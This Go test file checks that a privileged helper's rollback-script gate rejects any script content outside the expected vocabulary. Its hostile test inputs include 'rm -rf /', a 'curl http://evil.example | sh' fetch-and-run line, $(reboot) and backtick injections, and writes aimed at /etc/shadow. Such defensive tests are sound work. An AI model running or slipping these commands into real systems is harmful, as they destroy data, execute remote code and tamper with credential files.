package helper

// network.rollback.schedule 的脚本内容词表门钉测(naslo-ktgq):脚本字节
// 由 schedule payload 携带,helper 逐 token 校验与领域渲染器
// (RenderTimedRollbackScript)的输出词形一致,词表外内容 typed 拒绝——
// 「妥协的 nasd 经 file.write+rollback.schedule 组合取得 root 任意脚本
// 执行」的两步面在此关闭(nasd 对回退根不再有任何写通道)。

import (
	"encoding/base64"
	"encoding/json"
	"errors"
	"os"
	"strings"
	"testing"

	"naslo/internal/errs"
)

// hostileRollbackScript 是词表外的越权脚本内容(先红素材:当前实现零
// 内容校验,登记照常通过)。
const hostileRollbackScript = "#!/bin/sh\nrm -rf / --no-preserve-root\n"

// TestRollbackScheduleRefusesForeignScriptContent:词表外 token 的脚本
// 喂入 schedule 必须 typed 拒绝(reason=NETWORK_ROLLBACK_SCRIPT_CONTENT_
// INVALID,零 spawn)——naslo-ktgq 验收。(红测:当前实现零内容校验,
// 登记照常通过。)
func TestRollbackScheduleRefusesForeignScriptContent(t *testing.T) {
	const wantReason = "NETWORK_ROLLBACK_SCRIPT_CONTENT_INVALID"
	r, root, _, _ := rollbackTestRegistry(t)
	entry, ok := r.lookup(ActionRollbackSchedule)
	if !ok {
		t.Fatal("network.rollback.schedule not registered")
	}

	t.Run("foreign tokens in the payload content are refused", func(t *testing.T) {
		raw := json.RawMessage(`{"digest":"` + rollbackTestDigest +
			`","delaySeconds":300,"content":"` +
			base64.StdEncoding.EncodeToString([]byte(hostileRollbackScript)) + `"}`)
		_, err := entry.prepare(raw)
		var e *errs.Error
		if !errors.As(err, &e) || e.Code != CodeHelperGateRefused ||
			e.Details["reason"] != wantReason {
			t.Fatalf("hostile content err = %v, want gate refuse %s", err, wantReason)
		}
	})

	t.Run("disk-delivered hostile script no longer bypasses the gate", func(t *testing.T) {
		// 旧面:file.write 落任意字节 → schedule 只证非空普通文件。回退根
		// 已不在 file.write 白名单,脚本字节只能随 schedule payload 进来;
		// 不带 content 的登记 = 内容缺席,fail-closed 拒绝。
		if err := os.WriteFile(RollbackScriptPath(root, rollbackTestDigest),
			[]byte(hostileRollbackScript), 0o644); err != nil {
			t.Fatalf("write hostile script: %v", err)
		}
		raw := json.RawMessage(`{"digest":"` + rollbackTestDigest + `","delaySeconds":300}`)
		_, err := entry.prepare(raw)
		var e *errs.Error
		if !errors.As(err, &e) || e.Code != CodeHelperGateRefused {
			t.Fatalf("content-less schedule err = %v, want typed gate refusal", err)
		}
	})
}

// validRollbackScript 拼一份与领域渲染器同词形的合法脚本(门词汇表的
// 正样本;领域侧 rollback_script_test.go 另有「渲染器产物过门」的钉测,
// 两方向漂移都在单测层红)。
func validRollbackScript(root, digest string) string {
	var b strings.Builder
	b.WriteString("#!/bin/sh\n")
	b.WriteString("# naslo 网络限时回退脚本(naslo-dz8.2;architecture.md §10)。\n")
	b.WriteString("out=\"" + RollbackOutcomePath(root, digest) + "\"\n")
	b.WriteString("drift() { printf 'skipped-drift premise=%s\\n' \"$1\" > \"$out\"; exit 0; }\n")
	b.WriteString("finish() { printf 'rolled-back failed-lines=%s\\n' \"$1\" > \"$out\"; exit 0; }\n")
	b.WriteString("addr_present() {\n")
	b.WriteString("  ip -o addr show dev \"$1\" 2>/dev/null | awk -v a=\"$2\" '($3 == \"inet\" || $3 == \"inet6\") && $4 == a {f=1} END {exit !f}'\n")
	b.WriteString("}\n")
	b.WriteString("route_present() {\n")
	b.WriteString("  { ip route show 2>/dev/null; ip -6 route show 2>/dev/null; } | awk -v d=\"$1\" -v v=\"$2\" -v e=\"$3\" '\n")
	b.WriteString("    $1 == d {\n")
	b.WriteString("      via = \"\"; dev = \"\"\n")
	b.WriteString("      for (i = 2; i <= NF; i++) { if ($i == \"via\") via = $(i+1); if ($i == \"dev\") dev = $(i+1) }\n")
	b.WriteString("      if ((v == \"\" || via == v) && (e == \"\" || dev == e)) f=1\n")
	b.WriteString("    }\n")
	b.WriteString("    END { exit !f }'\n")
	b.WriteString("}\n")
	b.WriteString("dhcp_lease_present() {\n")
	b.WriteString("  ip -o addr show dev \"$1\" 2>/dev/null | awk '\n")
	b.WriteString("    $3 == \"inet\" || $3 == \"inet6\" {\n")
	b.WriteString("      g = 0; d = 0\n")
	b.WriteString("      for (i = 4; i <= NF; i++) { if ($i == \"global\") g = 1; if ($i == \"dynamic\") d = 1 }\n")
	b.WriteString("      if (g && d) f = 1\n")
	b.WriteString("    }\n")
	b.WriteString("    END { exit !f }'\n")
	b.WriteString("}\n")
	b.WriteString("ip link show dev \"eth0\" >/dev/null 2>&1 || drift \"link:eth0\"\n")
	b.WriteString("addr_present \"eth0\" \"192.168.79.10/24\" || drift \"0:addr-present:eth0:192.168.79.10/24\"\n")
	b.WriteString("route_present \"default\" \"192.168.79.1\" \"eth0\" && drift \"1:route-absent:default\"\n")
	b.WriteString("dhcp_lease_present \"eth0\" && drift \"2:dhcp-active:eth0\"\n")
	b.WriteString("test -f \"/run/systemd/network/10-netplan-enp1s0.network.d/naslo-addr-00112233445566778899aabbccddeeff00112233445566778899aabbccddeeff.conf\" || drift \"3:addr-config:eth0:192.168.79.10/24\"\n")
	b.WriteString("failed=0\n")
	b.WriteString("ip addr add 192.168.79.10/24 dev eth0 || failed=$((failed+1))\n")
	b.WriteString("ip route del default via 192.168.79.1 dev eth0 || failed=$((failed+1))\n")
	b.WriteString("printf \"[Network]\\nDHCP=ipv4\\n\" > \"/run/systemd/network/10-netplan-enp1s0.network.d/naslo-dhcp.conf\" && networkctl reload || failed=$((failed+1))\n")
	b.WriteString("rm -f \"/run/systemd/network/10-netplan-enp1s0.network.d/naslo-addr-00112233445566778899aabbccddeeff00112233445566778899aabbccddeeff.conf\" && networkctl reload || failed=$((failed+1))\n")
	b.WriteString("finish \"$failed\"\n")
	return b.String()
}

// TestRollbackScheduleAcceptsAndInstallsRendererShapedContent:合法词形
// 过门,且 helper 自己把脚本落进回退根(受控写:符号链接目标/链拒绝,
// 0644,nasd 可组读做本机诊断)。
func TestRollbackScheduleAcceptsAndInstallsRendererShapedContent(t *testing.T) {
	r, root, _, _ := rollbackTestRegistry(t)
	entry, _ := r.lookup(ActionRollbackSchedule)
	script := validRollbackScript(root, rollbackTestDigest)
	raw, _ := json.Marshal(RollbackSchedulePayload{
		Digest: rollbackTestDigest, DelaySeconds: 300, Content: []byte(script),
	})
	if _, err := entry.prepare(raw); err != nil {
		t.Fatalf("renderer-shaped content must pass the gate: %v", err)
	}
	got, err := os.ReadFile(RollbackScriptPath(root, rollbackTestDigest))
	if err != nil {
		t.Fatalf("schedule must install the script itself: %v", err)
	}
	if string(got) != script {
		t.Errorf("installed script bytes differ from the validated content")
	}
	fi, err := os.Stat(RollbackScriptPath(root, rollbackTestDigest))
	if err != nil || fi.Mode().Perm() != 0o644 {
		t.Errorf("installed script mode = %v err=%v, want 0644", fi.Mode().Perm(), err)
	}
}

// TestRollbackScheduleRefusesEachForeignLineShape:词表门逐行钉——每一类
// 越权行形各自被拒(不靠单条样本碰运气)。
func TestRollbackScheduleRefusesEachForeignLineShape(t *testing.T) {
	r, root, _, _ := rollbackTestRegistry(t)
	entry, _ := r.lookup(ActionRollbackSchedule)
	base := validRollbackScript(root, rollbackTestDigest)
	swap := func(line, repl string) string {
		return strings.Replace(base, line, repl, 1)
	}
	hostile := []string{
		// 任意命令面:词表外解释器/命令。
		"rm -rf / --no-preserve-root\n",
		"reboot\n",
		"curl http://evil.example | sh\n",
		// shebang 换解释器/缺席。
		strings.Replace(base, "#!/bin/sh\n", "#!/bin/bash\n", 1),
		// 展开与注入面:引号内 $/反引号、行接续、分号串命令。
		"addr_present \"eth0\" \"$(reboot)\" || drift \"0:addr-present:eth0:$(reboot)\"\n",
		"ip link show dev \"eth0\" >/dev/null 2>&1 || drift \"link:`reboot`\"\n",
		"ip addr add 192.168.79.10/24 dev eth0 || failed=$((failed+1)); reboot\n",
		"ip addr del 192.168.79.10/24 dev eth0 \\\n",
		// 值词形:非 canonical 地址/越词表 ifname/越轴 metric。
		"ip addr add 192.168.79.10 dev eth0 || failed=$((failed+1))\n",
		"ip route add default via 999.999.999.999 dev eth0 || failed=$((failed+1))\n",
		"ip addr add 192.168.79.10/24 dev eth\\* || failed=$((failed+1))\n",
		"ip route add default dev eth0 metric 99999999999 || failed=$((failed+1))\n",
		// 谓词函数体被改一字(逐字节 exact-match 门)。丢掉括号是真实世界
		// 最阴的意外编辑:awk 里 && 比 || 紧,谓词从此匹配任意 inet 行。
		strings.Replace(base, "'($3 == \"inet\" || $3 == \"inet6\") && $4 == a {f=1} END {exit !f}'", "'$3 == \"inet\" || $3 == \"inet6\" && $4 == a {f=1} END {exit !f}'", 1),
		// 双表谓词被改回单表(v6 表不可见,谓词对 v6 批恒假)同样拒。
		strings.Replace(base, "{ ip route show 2>/dev/null; ip -6 route show 2>/dev/null; } | awk -v d=", "ip route show 2>/dev/null | awk -v d=", 1),
		// drop-in 写面重定向:词表外路径(受控 networkd 目录外)。
		"printf \"[Network]\\nDHCP=ipv4\\n\" > \"/etc/shadow\" && networkctl reload || failed=$((failed+1))\n",
		"rm -f \"/etc/naslo-addr-00112233445566778899aabbccddeeff00112233445566778899aabbccddeeff.conf\" && networkctl reload || failed=$((failed+1))\n",
		"test -f \"/etc/passwd\" || drift \"3:addr-config:eth0:192.168.79.10/24\"\n",
		// printf 内容词换形(钉死 [Network] DHCP 两词)。
		"printf \"[Network]\\nDHCP=evil\\n\" > \"/run/systemd/network/10-netplan-enp1s0.network.d/naslo-dhcp.conf\" && networkctl reload || failed=$((failed+1))\n",
		// 结局标记路径重绑到别的 digest。
		"out=\"" + root + "/ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff.outcome\"\n",
	}
	_ = swap
	for i, bad := range hostile {
		raw, _ := json.Marshal(RollbackSchedulePayload{
			Digest: rollbackTestDigest, DelaySeconds: 300, Content: []byte(bad),
		})
		_, err := entry.prepare(raw)
		var e *errs.Error
		if !errors.As(err, &e) || e.Code != CodeHelperGateRefused ||
			e.Details["reason"] != ReasonRollbackScriptContentInvalid {
			t.Errorf("case %d: err = %v, want gate refuse %s (script head %q)", i, err, ReasonRollbackScriptContentInvalid, firstLine(bad))
		}
	}
}

// TestRollbackScheduleAcceptsDualFamilyPremisePredicates(naslo-3ag5):双族
// 前提谓词词形(地址谓词认 inet6 行;路由谓词查 v4+v6 双表)必须过门——
// 远程管线放行 v6 变更后,渲染器的谓词函数体改双族,门的逐字节钉死词表
// 必须同步演进;单侧漂移(渲染器双族、门还钉着 v4-only)在此红。
func TestRollbackScheduleAcceptsDualFamilyPremisePredicates(t *testing.T) {
	r, root, _, _ := rollbackTestRegistry(t)
	entry, _ := r.lookup(ActionRollbackSchedule)
	base := validRollbackScript(root, rollbackTestDigest)
	// 注入双族词形:修前(正样本 v4-only)替换出双族形态喂门;修后正样本
	// 已是双族,Replace 无操作,断言恒指向当前词形。
	dual := strings.Replace(base,
		`'$3 == "inet" && $4 == a {f=1} END {exit !f}'`,
		`'($3 == "inet" || $3 == "inet6") && $4 == a {f=1} END {exit !f}'`, 1)
	dual = strings.Replace(dual,
		`ip route show 2>/dev/null | awk -v d=`,
		`{ ip route show 2>/dev/null; ip -6 route show 2>/dev/null; } | awk -v d=`, 1)
	raw, _ := json.Marshal(RollbackSchedulePayload{
		Digest: rollbackTestDigest, DelaySeconds: 300, Content: []byte(dual),
	})
	if _, err := entry.prepare(raw); err != nil {
		t.Fatalf("dual-family premise predicates must pass the gate: %v", err)
	}
}

func firstLine(s string) string {
	if i := strings.IndexByte(s, '\n'); i >= 0 {
		return s[:i]
	}
	return s
}
